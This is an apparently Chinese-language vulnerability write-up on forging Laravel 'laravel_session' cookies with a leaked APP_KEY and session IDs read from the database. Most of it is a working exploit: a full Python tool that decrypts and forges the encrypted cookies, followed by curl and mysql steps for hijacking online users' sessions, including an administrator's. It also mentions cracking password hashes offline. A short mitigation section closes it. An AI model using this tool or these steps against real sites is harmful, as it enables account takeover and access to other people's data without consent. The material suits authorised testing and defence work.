# Laravel EncryptCookies 会话伪造（APP_KEY + database 会话表）

## 1. 原理

Laravel `EncryptCookies` 中间件加密每个 cookie 前，会先拼一个 **CookieValuePrefix**：

```php
// Illuminate\Cookie\CookieValuePrefix
public static function create($cookieName, $key)
{
    return hash_hmac('sha1', $cookieName.'v2', $key).'|';
}
```

所以 `laravel_session` cookie 的**明文**是：

```
<40 位 hex 的 HMAC_SHA1(APP_KEY, "laravel_sessionv2")>|<session id>
```

外层只是 `Illuminate\Encryption\Encrypter` 的信封，**不含任何服务端随机数**：

```
base64( json{ iv: base64(16B), value: base64(AES-256-CBC+Pkcs7), mac: hmac_sha256_hex(key, iv_b64+value_b64), tag: "" } )
```

结论：**APP_KEY = 伪造能力**。前缀不是额外的秘密，可以离线算出来。

会话 id 从哪来（session 驱动为 `database` 时）：

```sql
SELECT id, user_id, last_activity FROM <db>.sessions
ORDER BY last_activity DESC;
-- id 列为 40 位随机串；有效窗口 = SESSION_LIFETIME（默认 120 分钟）
```

拿到"某个在线用户的 id"就等价于拿到他的会话——**不需要他的 cookie，不需要口令**。

## 2. 完整脚本

```python
#!/usr/bin/env python3
# laravel_session_forge.py
# Laravel EncryptCookies cookie 离线解密 / 伪造
# 依赖: pip install pycryptodome
import base64, hashlib, hmac, json, os, sys, argparse

from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad


def load_key(app_key: str) -> bytes:
    app_key = app_key.strip()
    if app_key.startswith('base64:'):
        return base64.b64decode(app_key[len('base64:'):])
    return app_key.encode()


def cookie_prefix(app_key: bytes, cookie_name: str) -> str:
    # hash_hmac('sha1', $name.'v2', $key)  -> 40 hex chars + '|'
    return hmac.new(app_key, (cookie_name + 'v2').encode(), hashlib.sha1).hexdigest() + '|'


def _b64(b: bytes) -> str:
    return base64.b64encode(b).decode()


def encrypt_value(app_key: bytes, plaintext: bytes) -> str:
    iv = os.urandom(16)
    ct = AES.new(app_key, AES.MODE_CBC, iv).encrypt(pad(plaintext, 16))
    mac = hmac.new(app_key, (_b64(iv) + _b64(ct)).encode(), hashlib.sha256).hexdigest()
    payload = {'iv': _b64(iv), 'value': _b64(ct), 'mac': mac, 'tag': ''}
    return base64.b64encode(json.dumps(payload, separators=(',', ':')).encode()).decode()


def decrypt_value(app_key: bytes, cookie: str) -> bytes:
    payload = json.loads(base64.b64decode(cookie))
    iv_b64, val_b64 = payload['iv'], payload['value']
    ct = base64.b64decode(val_b64)
    mac = payload.get('mac', '')
    calc = hmac.new(app_key, (iv_b64 + val_b64).encode(), hashlib.sha256).hexdigest()
    if not hmac.compare_digest(calc, mac):
        raise ValueError('MAC mismatch (wrong APP_KEY?)')
    print('[+] MAC_OK=true', file=sys.stderr)
    return unpad(AES.new(app_key, AES.MODE_CBC, base64.b64decode(iv_b64)).decrypt(ct), 16)


def php_serialize_str(s: str) -> str:
    return 's:%d:"%s";' % (len(s.encode()), s)


def php_unserialize_str(s: str) -> str:
    # s:N:"....";  -> ......
    if s.startswith('s:') and s.endswith('";'):
        i = s.index(':"') + 2
        return s[i:-2]
    return s


def forge(app_key: bytes, cookie_name: str, session_id: str, mode: str = 'raw') -> str:
    raw = cookie_prefix(app_key, cookie_name) + session_id
    if mode == 'serialized':
        pt = php_serialize_str(raw)
    elif mode == 'raw':
        pt = raw
    else:  # auto：先裸串，服务端不认时再试序列化
        pt = raw
    return encrypt_value(app_key, pt.encode())


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('action', choices=['decrypt', 'forge', 'dump'])
    ap.add_argument('--key', required=True, help="APP_KEY，形如 base64:xxxx")
    ap.add_argument('--cookie', help='要解密的 cookie 值')
    ap.add_argument('--id', help='sessions 表中的 40 位 session id')
    ap.add_argument('--name', default='laravel_session', help='cookie 名（config session.cookie）')
    ap.add_argument('--mode', default='raw', choices=['raw', 'serialized'])
    a = ap.parse_args()

    key = load_key(a.key)
    if len(key) != 32:
        print(f'[!] key 长度 {len(key)} != 32，Laravel 需要 32 字节（base64 解码后）或 APP_KEY 已被覆盖', file=sys.stderr)

    if a.action == 'decrypt':
        pt = decrypt_value(key, a.cookie)
        s = pt.decode('utf-8', 'replace')
        print('[+] plaintext :', s)
        print('[+] unserialized:', php_unserialize_str(s))
        print('[+] prefix calc :', cookie_prefix(key, a.name))
    elif a.action == 'forge':
        c = forge(key, a.name, a.id, a.mode)
        print(c)
        print('# 用法: curl -sS -o /dev/null -w "%{http_code} %{size_download}\n" '
              '-H "Cookie: %s=%s" "http://<TARGET>/dashboard"' % (a.name, c), file=sys.stderr)
    elif a.action == 'dump':
        print('[+] prefix for', a.name, '=', cookie_prefix(key, a.name))
        print('[+] prefix for XSRF-TOKEN =', cookie_prefix(key, 'XSRF-TOKEN'))


if __name__ == '__main__':
    main()
```

## 3. 复现流程（含判据）

```bash
T=http://<TARGET>:9010
KEY='base64:<REDACTED>'          # .env 取得

# 3.1 取样本 cookie
curl -sS -i "$T/login" | grep -i '^set-cookie'

# 3.2 解密验证 APP_KEY（MAC_OK 必须 true）
python3 laravel_session_forge.py decrypt --key "$KEY" --cookie '<laravel_session 值>'
#   plaintext   = 28e1ce0d40901e459fa755a4084a7ba02e0c1737|<40位 id>
#   前缀与 HMAC_SHA1(APP_KEY,'laravel_sessionv2') 一致 → 前缀不是秘密
#   同法验证 XSRF-TOKEN：HMAC_SHA1(APP_KEY,'XSRF-TOKENv2')

# 3.3 只读会话表，挑一个在线用户
mysql -h <DB> -uroot -p'<REDACTED>' \
  -e "SELECT id,user_id,last_activity FROM <db>.sessions ORDER BY last_activity DESC LIMIT 5;"
#   判在线：last_activity > UNIX_TIMESTAMP()-7200（SESSION_LIFETIME=120）

# 3.4 伪造并打需要登录的页面
SID='<40位 session id>'
C=$(python3 laravel_session_forge.py forge --key "$KEY" --id "$SID" 2>/dev/null)
curl -sS -o /tmp/d.html -w '%{http_code} %{size_download}\n' -H "Cookie: laravel_session=$C" "$T/dashboard"
#   200 + 页面导航出现该用户名 → 接管成立
curl -sS -o /tmp/u.html -w '%{http_code} %{size_download}\n' -H "Cookie: laravel_session=$C" "$T/usuarios"

# 3.5 阴性对照（四组，全部必须 302 -> /login）
#   A: prefix 换成 40 个 0，session id 不变
#   B: 只发 session id，不带前缀
#   C: 原前缀 + 随机 40 位 id
#   D: 过期 session id（last_activity 超出 SESSION_LIFETIME）
```

**判据一句话**：正控 200 且页面身份是目标用户，四组负控全 302 → 会话伪造成立。若负控也 200，说明该页根本没鉴权，不能算本漏洞。

## 4. 实测结果（同族环境）

- 解密活体 cookie：`MAC_OK=true`，`laravel_session` 明文 = `<prefix>|<40位 id>`，前缀与 APP_KEY 的 HMAC-SHA1 计算结果逐字相同。
- 用会话表里**他人管理员**的 id 伪造 → `/dashboard` 200/12997B 页面显示该管理员；`/usuarios` 200/24264B 返回用户台账。
- 另一普通用户同法 → `/dashboard` 200/12995B、`/usuarios` 200/22674B、`/aplicaciones` 200/96266B。
- 负控：零前缀 / 仅 id / 随机 id / 过期 id（age≈4.4h）→ 全部 302 → `/login`。

## 5. 常见失败原因

| 现象 | 原因 |
|---|---|
| 解密 `MAC mismatch` | APP_KEY 没做 base64 解码；或拿到的是 `bootstrap/cache/config.php` 里的旧值 |
| 解密 OK，但服务端一律 302 | 载荷序列化标志不对（换 `--mode serialized`）；cookie 名不是 `laravel_session`；id 已过期/已被 regenerate |
| sessions 表里查不到 / 数据对不上 | `SESSION_DRIVER` 不是 `database`：file 驱动看 `storage/framework/sessions/<id>`，redis 驱动看 key |
| 200 但页面没有目标身份 | 命中了无鉴权页面，换明确需登录的页面并补负控 |
| key 长度 != 32 | APP_KEY 形式不对（`base64:` 前缀 + 32B base64），或读到的是别的应用 |

## 6. 边界与影响

- 只能沿用该在线用户已有权限，不能提权；会话过期即失效，需重新取 id。
- `sessions.payload` 同时含 `password_hash_sanctum` 等字段，同一读权限可顺带离线爆破口令。
- 利用链的实际门槛是 **APP_KEY 泄露 + 会话表可读**，本条在这两点都成立时才升级为"无口令接管"。
- 修复：APP_KEY 按最高级机密管理（泄露即等价于可伪造全部在线会话），轮换 APP_KEY 强制全站重新登录；收紧 DB 权限与网络暴露面。